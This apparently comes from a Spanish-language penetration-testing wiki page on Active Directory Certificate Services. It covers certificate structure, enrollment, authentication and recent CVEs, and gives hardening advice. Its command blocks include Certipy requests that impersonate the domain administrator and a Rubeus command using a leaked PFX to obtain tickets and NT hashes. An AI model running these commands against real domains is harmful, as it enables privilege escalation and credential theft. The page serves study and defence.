# <span class="translation-source-anchor" id="ad-certificates"></span>Certificados de AD

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Introducción

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Componentes de un certificado

- El **sujeto** del certificado identifica a su propietario.
- Una **clave pública** se empareja con una clave privada para vincular el certificado con su propietario legítimo.
- El **período de validez**, definido por las fechas **NotBefore** y **NotAfter** , indica durante cuánto tiempo es válido el certificado.
- Un **número de serie** único, asignado por la autoridad de certificación (CA), identifica cada certificado.
- El **emisor** es la CA que ha emitido el certificado.
- **SubjectAlternativeName** permite añadir nombres para el sujeto, lo que ofrece mayor flexibilidad de identificación.
- Las **restricciones básicas** indican si el certificado corresponde a una CA o a una entidad final y definen las restricciones de uso.
- Los **usos extendidos de clave (EKU)** especifican los fines concretos del certificado, como la firma de código o el cifrado de correo electrónico, mediante identificadores de objeto (OID).
- El **algoritmo de firma** especifica el método utilizado para firmar el certificado.
- La **firma**, creada con la clave privada del emisor, garantiza la autenticidad del certificado.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Consideraciones especiales

- Los **nombres alternativos del sujeto (SAN)** amplían la aplicabilidad de un certificado a varias identidades, algo esencial para los servidores con varios dominios. Los procesos de emisión segura son fundamentales para evitar riesgos de suplantación por parte de atacantes que manipulen la especificación SAN.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Autoridades de certificación (CA) en Active Directory (AD)

AD CS reconoce los certificados de CA en un bosque de AD mediante contenedores específicos, cada uno con una función distinta:<sup>[[4]](#references)</sup>

- El contenedor **Certification Authorities** contiene certificados de CA raíz de confianza.
- El contenedor **Enrolment Services** detalla las CA empresariales y sus plantillas de certificados.
- El objeto **NTAuthCertificates** incluye certificados de CA autorizados para la autenticación de AD.
- El contenedor **AIA (Authority Information Access)** facilita la validación de la cadena de certificados mediante certificados de CA intermedios y cruzados.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Obtención de certificados: flujo de solicitud de certificado de cliente

1. El proceso de solicitud comienza cuando los clientes buscan una CA empresarial.
2. Se crea una CSR con una clave pública y otros datos después de generar un par de claves pública y privada.
3. La CA evalúa la CSR según las plantillas de certificado disponibles y emite el certificado conforme a los permisos de la plantilla.
4. Una vez aprobada, la CA firma el certificado con su clave privada y se lo devuelve al cliente.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Plantillas de certificado

Definidas en AD, estas plantillas describen la configuración y los permisos para emitir certificados, incluidos los EKU permitidos y los derechos de inscripción o modificación, fundamentales para gestionar el acceso a los servicios de certificados.<sup>[[4]](#references)</sup>

**La versión del esquema de la plantilla es importante.** Las plantillas heredadas **v1** (por ejemplo, la plantilla integrada **WebServer** ) carecen de varios controles modernos de aplicación. La investigación sobre **ESC15/EKUwu** mostró que, en las **plantillas v1**, quien realiza la solicitud puede incluir en la CSR **políticas de aplicación/EKU** que tienen **preferencia sobre** los EKU configurados en la plantilla, lo que permite obtener certificados de autenticación de cliente, de agente de inscripción, o de firma de código con solo derechos de inscripción. Se recomienda usar **plantillas v2/v3**, eliminar o reemplazar las plantillas v1 predeterminadas y limitar estrictamente los EKU al propósito previsto.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Inscripción de certificados

El proceso de inscripción de certificados lo inicia un administrador que **crea una plantilla de certificado**, que luego **publica** una Autoridad de certificación (CA) empresarial. Así, la plantilla queda disponible para la inscripción de clientes, un paso que se lleva a cabo agregando el nombre de la plantilla al campo `certificatetemplates` de un objeto de Active Directory.<sup>[[4]](#references)</sup>

Para que un cliente pueda solicitar un certificado, se deben conceder **derechos de inscripción** . Estos derechos se definen mediante descriptores de seguridad en la plantilla de certificado y en la propia CA empresarial. Para que una solicitud se procese correctamente, deben concederse permisos en ambas ubicaciones.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Derechos de inscripción de plantillas

Estos derechos se especifican mediante entradas de control de acceso (ACE), que detallan permisos como:<sup>[[4]](#references)</sup>

- Derechos **Certificate-Enrollment** y **Certificate-AutoEnrollment** , cada uno asociado a GUID específicos.
- **ExtendedRights**, que permite todos los permisos extendidos.
- **FullControl/GenericAll**, que otorga control total sobre la plantilla.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Derechos de inscripción de la CA empresarial

Los derechos de la CA se describen en su descriptor de seguridad, al que se puede acceder desde la consola de administración de la autoridad de certificación. Algunas configuraciones incluso permiten el acceso remoto a usuarios con pocos privilegios, lo que podría suponer un riesgo de seguridad.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Controles adicionales de emisión

Pueden aplicarse ciertos controles, como:<sup>[[4]](#references)</sup>

- **Aprobación del administrador**: Las solicitudes quedan pendientes hasta que las apruebe un administrador de certificados.
- **Agentes de inscripción y firmas autorizadas**: Especifican el número de firmas requeridas en una CSR y los OID de política de aplicación necesarios.

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Métodos para solicitar certificados

Se pueden solicitar certificados mediante:<sup>[[4]](#references)</sup>

1. **Protocolo de inscripción de certificados de cliente de Windows** (MS-WCCE), mediante interfaces DCOM.
2. **Protocolo remoto ICertPassage** (MS-ICPR), mediante canalizaciones con nombre o TCP/IP.
3. La **interfaz web de inscripción de certificados**, con el rol de Inscripción web de entidad de certificación instalado.
4. El **Servicio de inscripción de certificados** (CES), junto con el servicio de directivas de inscripción de certificados (CEP).
5. El **Servicio de inscripción de dispositivos de red** (NDES) para dispositivos de red, mediante el Protocolo simple de inscripción de certificados (SCEP).

Los usuarios de Windows también pueden solicitar certificados mediante la interfaz gráfica de usuario (`certmgr.msc` o `certlm.msc`) o herramientas de línea de comandos (`certreq.exe` o el comando `Get-Certificate` de PowerShell).

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Autenticación mediante certificados

Active Directory (AD) admite la autenticación mediante certificados, principalmente mediante los protocolos **Kerberos** y **Secure Channel (Schannel)** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Proceso de autenticación Kerberos

En el proceso de autenticación Kerberos, la solicitud de un usuario de un vale de concesión de vales (TGT) se firma con la **clave privada** del certificado del usuario. El controlador de dominio somete esta solicitud a varias validaciones, entre ellas la **validez**, la **ruta** y el **estado de revocación** del certificado. Las validaciones también incluyen comprobar que el certificado procede de un origen de confianza y confirmar que el emisor está presente en el **almacén de certificados NTAUTH**. Las validaciones satisfactorias dan lugar a la emisión de un TGT. El objeto **`NTAuthCertificates`** de AD, que se encuentra en:

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

es fundamental para establecer la confianza en la autenticación mediante certificados.<sup>[[4]](#references)</sup>

Desde la implementación de **KB5014754** , la autenticación moderna de certificados Kerberos se centra principalmente en la **solidez de la asignación**, no solo en los EKU.<sup>[[2]](#references)</sup> En los bosques reforzados:

- Es posible que un certificado que solo incluya un **SAN UPN/DNS** ya no sea suficiente para iniciar sesión.
- El KDC prefiere una **vinculación sólida**, normalmente la **extensión de seguridad SID** (`1.3.6.1.4.1.311.25.2`) o una asignación explícita sólida en `altSecurityIdentities`.
- Si el certificado carece de una asignación sólida, los DC registran el **evento 39/41 de Kdcsvc** en modo de compatibilidad y deniegan la autenticación en modo de cumplimiento.
- En rutas de ataque mixtas, **ESC9/ESC16** son importantes porque eliminan la extensión SID de los certificados emitidos; después, los operadores recurren a asignaciones explícitas o a formatos SID de URL SAN cuando la ruta de ataque los admite.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Autenticación de Secure Channel (Schannel)

Schannel facilita conexiones TLS/SSL seguras. Durante el protocolo de enlace, el cliente presenta un certificado que, si se valida correctamente, autoriza el acceso.<sup>[[5]](#references)</sup> La asignación de un certificado a una cuenta de AD puede implicar la función **S4U2Self** de Kerberos o el **nombre alternativo del sujeto (SAN)** del certificado, entre otros métodos.<sup>[[4]](#references)</sup>

Schannel también es la alternativa práctica cuando **PKINIT** no está disponible. Por ejemplo, si un controlador de dominio no tiene un certificado adecuado de **inicio de sesión con tarjeta inteligente** , las herramientas `certipy auth`/PKINIT pueden no conseguir un TGT, pero el mismo certificado puede seguir siendo válido para autenticarse y realizar operaciones LDAP mediante **LDAPS** o **LDAP StartTLS** .

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>Enumeración de los servicios de certificados de AD

Los servicios de certificados de AD se pueden enumerar mediante consultas LDAP, que revelan información sobre las **autoridades de certificación empresariales (CA)** y sus configuraciones. Cualquier usuario autenticado en el dominio puede acceder a esto sin privilegios especiales.<sup>[[4]](#references)</sup> Herramientas como **[Certify](https://github.com/GhostPack/Certify)** y **[Certipy](https://github.com/ly4k/Certipy)** se utilizan para la enumeración y la evaluación de vulnerabilidades en entornos de AD CS.<sup>[[6]](#references)</sup>

Entre los comandos para usar estas herramientas se incluyen:

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Indicadores de enumeración de Certify y PKINIT con Rubeus

Las siguientes variantes de comandos de Certify conservan sus filtros y opciones de salida específicos.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus también puede usar un certificado PFX protegido con contraseña para la autenticación PKINIT y solicitar un TGT. El modificador opcional `/getcredentials` solicita un ticket de servicio U2U e intenta recuperar el hash NT de la cuenta:<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

Para conocer el abuso de plantillas y CA específico de ESC, consulta [Escalada de dominio mediante AD CS](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Vulnerabilidades recientes y actualizaciones de seguridad (2022-2025)

| Año | ID / Nombre | Impacto | Conclusiones clave |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – «Certifried» / ESC6 | *Escalada de privilegios* mediante la suplantación de certificados de cuentas de equipo durante PKINIT. | El parche está incluido en las actualizaciones de seguridad del **10 de mayo de 2022** . Los controles de auditoría y de asignación sólida se introdujeron mediante **KB5014754**; los entornos ya deberían estar en modo *Aplicación total* .  |
| 2023 | **CVE-2023-35350 / 35351** | *Ejecución remota de código* en los roles de inscripción web de AD CS (certsrv) y CES. | Las pruebas de concepto públicas son limitadas, pero los componentes IIS vulnerables suelen estar expuestos internamente. Parche disponible desde el martes de parches de **julio de 2023** .  |
| 2024 | **CVE-2024-49019** – «EKUwu» / ESC15 | En las **plantillas v1**, un solicitante con derechos de inscripción puede incluir **políticas de aplicación/EKU** en la CSR, que tienen prioridad sobre las EKU de la plantilla y generan certificados de autenticación de cliente, agente de inscripción o firma de código. | Corregido a partir del **12 de noviembre de 2024**. Sustituye las plantillas v1 (por ejemplo, la plantilla predeterminada WebServer) o reemplázalas por versiones posteriores, restringe las EKU según su finalidad y limita los derechos de inscripción. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Cronología de endurecimiento de Microsoft (KB5014754)

Microsoft introdujo una implementación en tres fases (Compatibilidad → Auditoría → Aplicación) para alejar la autenticación de certificados Kerberos de las asignaciones implícitas débiles. A partir del **11 de febrero de 2025**, los controladores de dominio cambian automáticamente a **Aplicación completa** si no se establece el valor del Registro `StrongCertificateBindingEnforcement`. Más adelante, Microsoft actualizó la cronología para que sea posible volver al modo de compatibilidad hasta la actualización de seguridad del **9 de septiembre de 2025** .<sup>[[2]](#references)</sup> Los administradores deben:

1. Aplicar parches a todos los controladores de dominio y servidores de AD CS (de mayo de 2022 o posteriores).
2. Supervisar los eventos con ID 39/41 para detectar asignaciones débiles durante la fase de *Auditoría* .
3. Volver a emitir los certificados de autenticación de cliente con la nueva **extensión SID** o configurar asignaciones manuales sólidas antes de que la aplicación bloquee las asignaciones débiles.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Notas para operadores de bosques reforzados

- **ESC1/ESC6 por sí solos ya no cuentan toda la historia** en entornos de 2025 en adelante. Si solicita un certificado para otra entidad de seguridad, normalmente también necesita un artefacto de asignación sólida, como la extensión SID o una asignación explícita.
- **ESC15 (EKUwu)** resulta útil sobre todo en entornos sin parches, porque convierte plantillas **v1** inocuas, como **WebServer** , en certificados capaces de autenticación o de actuar como agentes de inscripción mediante la inyección de **Directivas de aplicación**. PKINIT de Kerberos sigue evaluando los EKU, pero **LDAP Schannel** también admite las directivas de aplicación, por lo que los abusos basados en LDAP siguen siendo relevantes.<sup>[[1]](#references)</sup>
- **ESC16** es una configuración que afecta a toda la CA: si la CA deshabilita globalmente la extensión de seguridad SID, todos los certificados emitidos recurren a un comportamiento de asignación más débil, a menos que la cadena de ataque inyecte un SID mediante otro formato compatible.
- **Los permisos de ESC7 son distintos:** un permiso de CA `ManageCA` puede permitir cambios en configuraciones como `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6), mientras que `ManageCertificates` controla la aprobación de solicitudes. Una denegación explícita de los permisos de administrador de certificados puede bloquear esa vía de aprobación aunque también haya un permiso de autorización; evalúe la ACL efectiva de la CA antes de encadenar configuraciones y plantillas. Consulte la [evaluación de ACL de CA de Microsoft](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Mejoras en detección y protección

* El **sensor de AD CS de Defender for Identity (2023-2024)** ahora ofrece evaluaciones de postura para ESC1-ESC8/ESC11 y genera alertas en tiempo real, como *«Emisión de un certificado de controlador de dominio para un equipo que no es un controlador de dominio»* (ESC8) y *«Impedir la inscripción de certificados con directivas de aplicación arbitrarias»* (ESC15). Asegúrese de que los sensores estén implementados en todos los servidores de AD CS para aprovechar estas detecciones.<sup>[[3]](#references)</sup>
* Deshabilite o limite estrictamente la opción **«Incluir en la solicitud»** en todas las plantillas; prefiera valores SAN/EKU definidos explícitamente.
* Quite **Cualquier propósito** o **Sin EKU** de las plantillas, salvo que sea absolutamente necesario (esto aborda los escenarios ESC2).
* Exija la **aprobación del administrador** o flujos de trabajo específicos de agente de inscripción para las plantillas confidenciales (p. ej., WebServer/CodeSigning).
* Restrinja la inscripción web (`certsrv`) y los puntos de conexión CES/NDES a redes de confianza o protéjalos mediante autenticación con certificado de cliente.
* Exija el cifrado de la inscripción por RPC (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`) para mitigar ESC11 (retransmisión RPC). La opción está **habilitada de forma predeterminada**, pero a menudo se deshabilita para clientes antiguos, lo que vuelve a abrir el riesgo de retransmisión.
* Proteja los **puntos de conexión de inscripción basados en IIS** (CES/Certsrv): deshabilite NTLM cuando sea posible o exija HTTPS + Protección ampliada para bloquear las retransmisiones ESC8.

Evalúe ESC11 en el host que ejecuta la CA, que puede ser un servidor miembro del dominio y no un controlador de dominio. Lea `InterfaceFlags` de la CA activa en `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`; un valor ilegible o ausente implica un resultado desconocido, no demuestra que el cifrado RPC esté deshabilitado. Un bit `IF_ENFORCEENCRYPTICERTREQUEST` desactivado es una pista de configuración que aún requiere un punto de conexión RPC de inscripción accesible, credenciales que se puedan coaccionar y una plantilla de certificado utilizable. Para ESC8, un desafío NTLM HTTP por sí solo no basta: confirme que exista un punto de conexión de inscripción operativo.

---

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [EKUwu: no es otro ESC de AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754: cambios en la autenticación basada en certificados en los controladores de dominio de Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Evaluaciones de la postura de seguridad de los certificados - Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned: abuso de los Servicios de certificados de Active Directory](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [¿Qué es la autenticación de cliente SSL/TLS y cómo funciona?](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
